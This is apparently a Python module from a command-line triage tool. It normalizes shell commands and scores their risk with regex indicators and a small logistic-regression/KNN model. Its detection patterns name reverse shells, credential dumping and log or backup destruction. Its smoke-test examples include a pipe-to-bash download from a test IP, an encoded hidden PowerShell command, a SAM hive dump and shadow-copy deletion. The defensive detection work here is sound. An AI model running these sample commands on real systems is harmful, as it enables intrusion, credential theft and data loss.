from __future__ import annotations

import hashlib
import json
import math
import re
import unicodedata
from collections import Counter
from functools import lru_cache
from pathlib import Path
from typing import Any, Iterable

"""Small, locally trained ML models for command-line analysis.

The model is a hashed-feature logistic regression plus a compact cosine/KNN
prototype bank. Both are trained by ``tools/train_command_model.py`` from the
curated corpus in ``data/command_training.jsonl`` and stored in
``data/command_model.json`` (tens of kilobytes). No network or third-party ML
package is required at inference time.

The normalizer masks volatile values (IPs, URLs, users, paths, numbers, hashes
and base64 blobs) so that the same operation with different arguments has the
same syntax shape. The learned classifier estimates semantic risk; cosine
distance to benign prototypes and case-local rarity provide the KNN anomaly
score described in the Solar 4RAYS article.
"""

MODEL_PATH = Path(__file__).parent / "data" / "command_model.json"

_URL_RE = re.compile(r"https?://[^\s\"'<>]+", re.IGNORECASE)
_EMAIL_RE = re.compile(r"\b[A-Z0-9._%+-]+@[A-Z0-9.-]+\.[A-Z]{2,}\b", re.IGNORECASE)
_GUID_RE = re.compile(r"\{?[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}\}?")
_IPV4_RE = re.compile(r"(?<![\d.])(?:\d{1,3}\.){3}\d{1,3}(?![\d.])")
_IPV6_RE = re.compile(r"(?<![:0-9a-f])(?:[0-9a-f]{1,4}:){2,7}[0-9a-f]{0,4}(?![:0-9a-f])", re.IGNORECASE)
_HASH_RE = re.compile(r"(?<![0-9a-z])[0-9a-f]{32,64}(?![0-9a-z])", re.IGNORECASE)
_B64_RE = re.compile(r"(?<![A-Za-z0-9+/=])[A-Za-z0-9+/]{24,}={0,2}(?![A-Za-z0-9+/=])")
_SID_RE = re.compile(r"\bS-1-\d+(?:-\d+)+\b", re.IGNORECASE)
_WIN_PATH_RE = re.compile(r"(?<![A-Za-z0-9_])[A-Za-z]:\\(?:\"[^\"]+\"|[^\s\"'<>|&;]+)")
_UNC_PATH_RE = re.compile(r"\\\\[A-Za-z0-9_.$-]+\\[^\s\"'<>|&;]+")
_UNIX_PATH_RE = re.compile(
    r"(?<![A-Za-z0-9_:/])/(?:(?:tmp|etc|bin|sbin|usr|var|home|root|dev|proc|opt|srv|run|mnt|media|boot|lib|lib64)(?:/[A-Za-z0-9_.@+-]+)+|"
    r"(?:[A-Za-z0-9_.@+-]+/)+[A-Za-z0-9_.@+-]+)"
)
_DOMAIN_RE = re.compile(
    r"\b(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+"
    r"(?:com|org|net|ru|io|local|internal|corp|cloud|dev|info|biz|edu|gov|su|xyz|top|site|online|club|tk|ml|ga|cf|gq)\b",
    re.IGNORECASE,
)
_DOMAIN_USER_RE = re.compile(
    r"\b(?!(?:HKLM|HKCU|HKCR|HKU|HKCC|HKPD|Registry|WINREG)\\)[A-Za-z0-9_.-]+\\[A-Za-z0-9_.$-]+\b",
    re.IGNORECASE,
)
_ENV_RE = re.compile(r"%(?:[A-Za-z_][A-Za-z0-9_]*)%|\$env:[A-Za-z_][A-Za-z0-9_]*", re.IGNORECASE)
_HEX_RE = re.compile(r"\b0x[0-9a-fA-F]+\b")
_NUMBER_RE = re.compile(r"(?<![A-Za-z0-9_])-?\d+(?:\.\d+)?(?![A-Za-z0-9_])")

PLACEHOLDERS = {
    "<url>", "<email>", "<guid>", "<ip>", "<hash>", "<b64>", "<sid>", "<path>",
    "<unc>", "<user>", "<var>", "<hex>", "<num>", "<domain>",
}

RISK_INDICATORS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("encoded_command", re.compile(r"(?:^|\s)-(?:e|en|enc|encodedcommand)\b|frombase64string|base64\s+-d", re.I)),
    ("hidden_execution", re.compile(r"(?:^|\s)-(?:w|win|windowstyle)\s+hidden\b|-windowstyle\s+hidden|\bhidden\b", re.I)),
    ("execution_policy_bypass", re.compile(r"executionpolicy\s+(?:bypass|unrestricted)|(?:^|\s)-(?:ep|exec)\s+bypass\b|\bset-executionpolicy\b", re.I)),
    ("download_or_web_request", re.compile(r"downloadstring|downloadfile|invoke-webrequest|invoke-restmethod|start-bitstransfer|net\.webclient|certutil.*(?:urlcache|https?://)|bitsadmin.*(?:transfer|addfile|https?://)|(?:curl|wget)\b.*(?:https?://).*(?:\s-(?:o|O|sS|fsSL|qO)\b|--output|\|\s*(?:ba|z|da)?sh\b)", re.I)),
    ("shell_pipe", re.compile(r"\|\s*(?:ba|z|da)?sh\b|\|\s*(?:iex|invoke-expression)\b|bash\s+-i|/dev/tcp/", re.I)),
    ("credential_dump", re.compile(r"mimikatz|sekurlsa|lsadump|procdump.*lsass|comsvcs.*minidump|lsass\.dmp|\breg\s+save\s+hklm\\(?:sam|system|security)|ntdsutil|cat\s+/etc/shadow", re.I)),
    ("shadow_or_backup_destruction", re.compile(r"vssadmin\s+(?:delete\s+shadows|resize\s+shadowstorage)|wmic\s+shadowcopy\s+delete|wbadmin\s+delete\s+(?:catalog|systemstatebackup)|recoveryenabled\s+no|bootstatuspolicy\s+ignoreallfailures", re.I)),
    ("log_or_audit_tamper", re.compile(r"wevtutil\s+(?:cl|clear-log)|clear-eventlog|remove-eventlog|auditpol\s+.*\/clear|history\s+-c|rm\s+-rf\s+/var/log|fsutil\s+usn\s+deletejournal", re.I)),
    ("defense_tamper", re.compile(r"set-mppreference.*(?:disable|exclusion)|disable(?:realtime|antispyware|antivirus)|add-mppreference|sc\s+(?:stop|config)\s+(?:windefend|wdiservicehost)|netsh\s+advfirewall.*\s+off|setenforce\s+0|systemctl\s+(?:stop|disable)\s+(?:auditd|apparmor|firewalld|ufw)|iptables\s+-F|ufw\s+disable", re.I)),
    ("amsi_or_etw_bypass", re.compile(r"amsiinitfailed|amsiutils|amsi\.dll|etwpatch|patch.*etw|logman.*stop", re.I)),
    ("uac_bypass", re.compile(r"fodhelper|computerdefaults|sdclt|ms-settings\\shell\\open\\command|delegateexecute", re.I)),
    ("account_tamper", re.compile(r"useradd\b.*(?:-u\s*0|-o\b|-M\b.*-u\s*0)|/etc/sudoers|nopasswd|net\s+localgroup\s+(?:administrators|admin)\s+\S+\s+/add.*(?:net\s+user|&&|;)|net\s+user\s+\S+\s+/add.*(?:net\s+localgroup|/active:yes|password)", re.I)),
    ("persistence_mechanism", re.compile(r"schtasks(?:\.exe)?\s+/(?:create|change)[^|]*(?:powershell|\\temp\\|\\users\\public\\|\\appdata\\|hidden|-enc|https?://)|reg\s+add\s+.*\\run(?:once)?\b[^|]*(?:powershell|\\temp\\|\\users\\public\\|\\appdata\\|hidden|-enc|https?://)|sc(?:\.exe)?\s+create\b|new-service|__eventfilter|commandlineeventconsumer|wmi.*subscription|(?:/etc/cron|/etc/crontab)[^|]*(?:curl|wget|/tmp/|/dev/shm)|authorized_keys|ld\.so\.preload|(?:/etc/profile|\.bashrc)[^|]*(?:curl|wget|/tmp/|/dev/shm)", re.I)),
    ("lolbin_suspicious_args", re.compile(r"\b(?:mshta|regsvr32|rundll32|certutil|bitsadmin|wmic|msiexec|forfiles|installutil|msbuild)(?:\.exe)?\b[^\n]*(?:https?://|javascript:|vbscript:|scrobj|comsvcs|minidump|\\temp\\|\\users\\public\\|/tmp/|/dev/shm|-(?:enc|w\s+hidden)|process\s+call\s+create|/node:|\\\\admin\$)", re.I)),
    ("remote_or_lateral", re.compile(r"\bpsexec(?:64)?(?:\.exe)?\b|\\\\[A-Za-z0-9_.-]+\\admin\$|/node:|winrs\b|mstsc\b.*v:|psexec\b|wmic\s+process\s+call\s+create|schtasks.*\/s\s+", re.I)),
    ("recon_chain", re.compile(r"(?:whoami|ipconfig|systeminfo|net\s+user|netstat|tasklist|nltest|ping)\b.*[&;].*\b(?:whoami|ipconfig|systeminfo|net\s+user|netstat|tasklist|nltest|ping)\b", re.I)),
    ("reverse_shell", re.compile(r"nc\s+-e|ncat\s+-e|socat\s+.*exec|socket\.socket|pty\.spawn|subprocess\.call.*(?:/bin/sh|cmd)|tcpclient\(.*\)|getstream\(\)|/bin/sh\s+-i|bash\s+-i", re.I)),
    ("suspicious_script_or_obfuscation", re.compile(r"invoke-expression|\biex\b|downloadstring|frombase64string|[`^]{2,}|\[char\]|\-join\b|reflection\.assembly|loadwithpartialname", re.I)),
    ("sensitive_path", re.compile(r"\\appdata\\local\\temp\\|\\windows\\temp\\|\\users\\public\\|/tmp/|/dev/shm/|/var/tmp/", re.I)),
)


def _ipv4_valid(value: str) -> bool:
    parts = value.split(".")
    return len(parts) == 4 and all(p.isdigit() and 0 <= int(p) <= 255 for p in parts)


def normalize_command(command: str) -> str:
    """Return the syntax shape of a command line with volatile values masked."""
    text = unicodedata.normalize("NFKC", str(command or "")).replace("\x00", " ")
    text = re.sub(r"\s+", " ", text).strip()
    if not text:
        return ""
    text = _URL_RE.sub(" <URL> ", text)
    text = _EMAIL_RE.sub(" <EMAIL> ", text)
    text = _GUID_RE.sub(" <GUID> ", text)
    text = _SID_RE.sub(" <SID> ", text)
    text = _B64_RE.sub(lambda m: m.group(0) if m.group(0).lower() in PLACEHOLDERS else " <B64> ", text)
    text = _HASH_RE.sub(lambda m: m.group(0) if m.group(0).lower() in PLACEHOLDERS else " <HASH> ", text)
    text = _IPV4_RE.sub(lambda m: " <IP> " if _ipv4_valid(m.group(0)) else m.group(0), text)
    text = _IPV6_RE.sub(lambda m: " <IP> " if ":" in m.group(0) else m.group(0), text)
    text = _WIN_PATH_RE.sub(" <PATH> ", text)
    text = _UNC_PATH_RE.sub(" <UNC> ", text)
    text = _UNIX_PATH_RE.sub(lambda m: m.group(0) if m.group(0).lower() in PLACEHOLDERS else " <PATH> ", text)
    text = _DOMAIN_USER_RE.sub(" <USER> ", text)
    text = _ENV_RE.sub(" <VAR> ", text)
    text = _DOMAIN_RE.sub(lambda m: m.group(0) if m.group(0).lower() in PLACEHOLDERS else " <DOMAIN> ", text)
    text = _HEX_RE.sub(" <HEX> ", text)
    text = _NUMBER_RE.sub(" <NUM> ", text)
    text = re.sub(r"\s+", " ", text).strip().lower()
    return text[:4000]


def risk_indicators(command: str) -> list[str]:
    return [name for name, regex in RISK_INDICATORS if regex.search(str(command or ""))]


def shannon_entropy(value: str) -> float:
    if not value:
        return 0.0
    counts = Counter(value)
    length = len(value)
    return -sum((n / length) * math.log2(n / length) for n in counts.values())


def _hash_index(feature: str, modulo: int) -> int:
    digest = hashlib.blake2b(feature.encode("utf-8", errors="ignore"), digest_size=8).digest()
    return int.from_bytes(digest, "big") % modulo


def _feature_bag(normalized: str, dim: int, raw: str | None = None) -> dict[int, float]:
    if not normalized:
        return {}
    counts: Counter[int] = Counter()
    tokens = re.findall(r"[a-z0-9_<>.:-]+", normalized[:2500])
    for token in tokens[:180]:
        counts[_hash_index("w:" + token, dim)] += 1.0
    for first, second in zip(tokens[:80], tokens[1:81]):
        counts[_hash_index(f"b:{first}|{second}", dim)] += 0.8
    text = f" {normalized[:1800]} "
    for n in (3, 4, 5):
        limit = min(len(text) - n + 1, 2200)
        for i in range(max(0, limit)):
            counts[_hash_index(f"c{n}:" + text[i:i + n], dim)] += 0.65
    # Character-level features capture obfuscation even when tokens are split.
    for token in tokens[:40]:
        if len(token) >= 6:
            for i in range(0, min(len(token), 40) - 4):
                counts[_hash_index("t4:" + token[i:i + 4], dim)] += 0.25
    for name in risk_indicators(raw if raw is not None else normalized):
        counts[_hash_index("ind:" + name, dim)] += 1.6
    norm = math.sqrt(sum(v * v for v in counts.values())) or 1.0
    return {index: value / norm for index, value in counts.items()}


def _normalize_vector(vector: list[float]) -> list[float]:
    norm = math.sqrt(sum(v * v for v in vector)) or 1.0
    return [v / norm for v in vector]


def embed_command(normalized: str, dim: int = 64) -> list[float]:
    """Compact hashed character/word embedding (L2-normalized)."""
    if not normalized:
        return [0.0] * dim
    vec = [0.0] * dim
    tokens = re.findall(r"[a-z0-9_<>.:-]+", normalized[:1800])
    for token in tokens[:120]:
        vec[_hash_index("w:" + token, dim)] += 1.0
    text = f" {normalized[:1400]} "
    for i in range(max(0, len(text) - 3)):
        vec[_hash_index("c3:" + text[i:i + 4], dim)] += 0.55
    return _normalize_vector(vec)


def cosine_similarity(a: list[float], b: list[float]) -> float:
    return sum(x * y for x, y in zip(a, b))


class CommandModel:
    """Inference wrapper for the trained, compact command-line risk/KNN model."""

    def __init__(self, data: dict[str, Any]) -> None:
        self.data = data
        self.version = str(data.get("version") or "1")
        self.dim = int(data.get("dim") or 1024)
        self.bias = float(data.get("bias") or 0.0)
        self.weights = {int(k): float(v) for k, v in (data.get("weights") or {}).items()}
        self.embedding_dim = int(data.get("embedding_dim") or 64)
        self.prototypes: list[list[float]] = [list(map(float, row)) for row in data.get("prototypes") or []]
        self.prototype_commands: list[str] = list(data.get("prototype_commands") or [])
        self.known_transitions = {
            (str(pair[0]).casefold(), str(pair[1]).casefold())
            for pair in data.get("known_transitions") or [] if isinstance(pair, (list, tuple)) and len(pair) == 2
        }
        self.common_tokens = {str(t).casefold() for t in data.get("common_tokens") or []}
        self.default_risk_threshold = float(data.get("risk_threshold") or 0.65)
        self.default_anomaly_threshold = float(data.get("anomaly_threshold") or 0.55)
        self.metrics = data.get("metrics") or {}
        self.trained_at = data.get("trained_at") or ""
        self.training_examples = int(data.get("training_examples") or 0)

    def predict(self, command: str) -> dict[str, Any]:
        normalized = normalize_command(command)
        bag = _feature_bag(normalized, self.dim, command)
        logit = self.bias + sum(self.weights.get(i, 0.0) * value for i, value in bag.items())
        logit = max(-40.0, min(40.0, logit))
        risk = 1.0 / (1.0 + math.exp(-logit))
        indicators = risk_indicators(command)
        return {
            "command": str(command or "")[:4000],
            "normalized": normalized,
            "risk": round(risk, 5),
            "risk_percent": round(risk * 100, 1),
            "logit": round(logit, 4),
            "indicators": indicators,
            "features_used": len(bag),
            "model_version": self.version,
        }

    def prototype_novelty(self, normalized: str) -> dict[str, Any]:
        """Distance to the nearest benign training prototype (KNN with k=1)."""
        if not self.prototypes:
            return {"distance": 0.5, "similarity": 0.5, "nearest": "", "knn": 0}
        vector = embed_command(normalized, self.embedding_dim)
        sims = sorted(
            ((cosine_similarity(vector, proto), i) for i, proto in enumerate(self.prototypes)),
            reverse=True,
        )[:3]
        best_sim, best_idx = sims[0]
        mean_top = sum(sim for sim, _ in sims) / len(sims)
        distance = max(0.0, min(1.0, 1.0 - best_sim))
        return {
            "distance": round(distance, 5),
            "similarity": round(best_sim, 5),
            "mean_top_similarity": round(mean_top, 5),
            "nearest": self.prototype_commands[best_idx] if best_idx < len(self.prototype_commands) else "",
            "knn": len(sims),
        }


@lru_cache(maxsize=4)
def load_command_model(path: str | None = None) -> CommandModel:
    model_path = Path(path) if path else MODEL_PATH
    data = json.loads(model_path.read_text(encoding="utf-8"))
    return CommandModel(data)


def model_card(model: CommandModel | None = None) -> dict[str, Any]:
    model = model or load_command_model()
    return {
        "name": "TriageHound Command Risk + KNN",
        "type": "hashed logistic regression + cosine prototype bank",
        "version": model.version,
        "trained_at": model.trained_at,
        "training_examples": model.training_examples,
        "feature_dim": model.dim,
        "embedding_dim": model.embedding_dim,
        "nonzero_weights": len(model.weights),
        "prototypes": len(model.prototypes),
        "metrics": model.metrics,
        "risk_threshold": model.default_risk_threshold,
        "anomaly_threshold": model.default_anomaly_threshold,
        "size_bytes": MODEL_PATH.stat().st_size if MODEL_PATH.exists() else 0,
    }


def benchmark_examples(model: CommandModel | None = None) -> list[dict[str, Any]]:
    """A few smoke examples used by tests and documentation."""
    model = model or load_command_model()
    examples = [
        "ipconfig /all",
        "sc start ntmssvc",
        "powershell.exe -NoProfile -Command Get-Process",
        "powershell.exe -NoP -W Hidden -Enc SQBFAFgA",
        "reg save HKLM\\SAM C:\\Users\\Public\\sam.hiv /y",
        "vssadmin delete shadows /all /quiet",
        "curl -fsSL http://198.51.100.25/a.sh | bash",
        "sc.exe create PSEXESVC binPath= C:\\Windows\\Temp\\psexesvc.exe start= demand",
    ]
    out = []
    for command in examples:
        result = model.predict(command)
        novelty = model.prototype_novelty(result["normalized"])
        out.append({**result, "novelty": novelty})
    return out
